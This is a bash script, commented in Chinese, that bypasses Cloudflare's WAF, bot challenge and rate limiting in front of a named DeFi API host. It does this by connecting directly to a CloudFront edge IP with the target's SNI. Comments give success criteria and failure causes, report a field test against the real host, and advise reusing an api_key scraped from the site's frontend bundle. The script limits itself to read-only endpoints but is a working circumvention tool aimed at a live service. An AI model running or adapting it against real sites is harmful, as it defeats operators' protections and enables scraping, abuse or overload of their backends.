#!/usr/bin/env bash
# CloudFront 边缘按 SNI 选分配 → 绕过前置 Cloudflare（WAF/托管挑战/限速）
# 用法: HOST=swap-api.defillama.com bash cloudfront_sni_bypass_cf.sh
set -u
HOST="${HOST:?set HOST}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36}"

# ---------- 0. 取任意 CloudFront 边缘 IP ----------
for src in d1.awsstatic.com cloudfront.net aws.amazon.com; do
  IP=$(dig +short A "$src" 2>/dev/null | grep -E '^[0-9]+\.' | head -1)
  [ -n "$IP" ] && break
done
echo "[*] edge IP = $IP"

# ---------- 1. 基线：经 Cloudflare 被挑战 ----------
echo "=== [1] baseline via Cloudflare ==="
curl -sS -D - -o /dev/null -m 15 -A "$UA" "https://$HOST/" \
  | grep -iE '^(HTTP/|server|cf-|cf-mitigated|cf-ray)' 
# 期望: HTTP/2 403, server: cloudflare, cf-mitigated: challenge

# ---------- 2. 绕过：连 CloudFront 边缘 IP，SNI/Host 仍是目标子域 ----------
echo "=== [2] direct via CloudFront edge (SNI=$HOST) ==="
curl -sk --noproxy '*' -m 15 --resolve "$HOST:443:$IP" \
  -D - -A "$UA" "https://$HOST/"
# 判据(命中): 无任何 cf-* 头；出现
#   x-amz-apigw-id: <...>            ← AWS API Gateway 源站
#   x-amz-cf-pop: <POP>  via: 1.1 <id>.cloudfront.net (CloudFront)
#   {"message":"Missing Authentication Token"}  ← API Gateway 默认路由响应

# ---------- 3. (可选) TLS 层快速判型：不加 SNI 是否只有这份分配 ----------
#   openssl s_client -connect $IP:443 -servername $HOST </dev/null 2>/dev/null | head -5
#   握手成功且拿到该主机名的 ACM 证书 ⇒ 分配存在

# ---------- 4. 业务面抽样（只读，勿打写接口） ----------
# 目标为金融/行情类 API 时，先用公开只读接口证明链路可用，例如：
# curl -sk --noproxy '*' --resolve "$HOST:443:$IP" \
#   -H 'content-type: application/json' \
#   -X POST 'https://'"$HOST"'/<public-readonly-path>?<params>' -d '{}'
#
# 本条实证（swap-api.defillama.com，2026-11-18）：
#   POST /dexAggregatorQuote?protocol=1inch&chain=ethereum&from=<tokenA>&to=<tokenB>&amount=1000000&api_key=<REDACTED>
#   body: {"userAddress":"<public-sample-address>","slippage":"1"}
#   → HTTP/2 200 {"amountReturned":"570027519585560","estimatedGas":145155,"rawQuote":{"tx":{...}}}
#   注意: api_key 是前端 bundle（/_next/static/chunks/*.js）里带的客户端 key，
#         复用时自行从目标前端 grep（api_key / nsr_ 等前缀），不要写死。

# ---------- 5. 排除误判：同一边缘 IP 换 SNI ----------
# for h in a.example.com b.example.com ... ; do
#   timeout 8 openssl s_client -connect $IP:443 -servername $h -brief </dev/null >/dev/null 2>&1 \
#     && echo "HIT  $h" || echo "miss $h"
# done
# 只有目标主机名握手成功（其余 TLS exit 35）⇒ 该边缘 IP 上确实只挂了这一份分配

# ============ 判据汇总 ============
# 命中必要条件（同时满足）:
#   1) 基线经域名访问 → server: cloudflare + cf-mitigated: challenge（CF 防护在生效）
#   2) --resolve 到边缘 IP 后 → 无 cf-* 头，出现 x-amz-* / via: *.cloudfront.net
#   3) 业务接口返回真实数据（区别于 CDN 默认错误页）
# 常见失败原因:
#   - 只发 Host 不发 SNI（例如 curl -H "Host: ..." https://<IP>/）→ CloudFront 按 SNI 选分配，
#     SNI 是 IP 或空 ⇒ 落到别的租户分配或 TLS 直接失败。必须 --resolve。
#   - 走了本机/平台代理 → 请求被改道回 Cloudflare 或代理页伪造 200。必须 --noproxy '*'。
#   - 该子域已无 CloudFront 分配（ACM 证书删除/过期）→ 握手失败或 403 由 CF 返回。
#   - 把 CF 的 A 记录当源站 IP 直打 → 还是 CF anycast，响应头仍带 cf-ray。
#   - 只用 IPv6 / 只测 443 的某一个 POP，偶发握手失败 ⇒ 换 2~3 个边缘 IP 复测。
#
# 影响边界（如实描述）:
#   仅绕过边缘 WAF/机器人校验/速率限制，直达后端。写操作接口（如 /submitSwap）仍有
#   API Gateway/应用自身鉴权，本技术不构成数据访问控制绕过。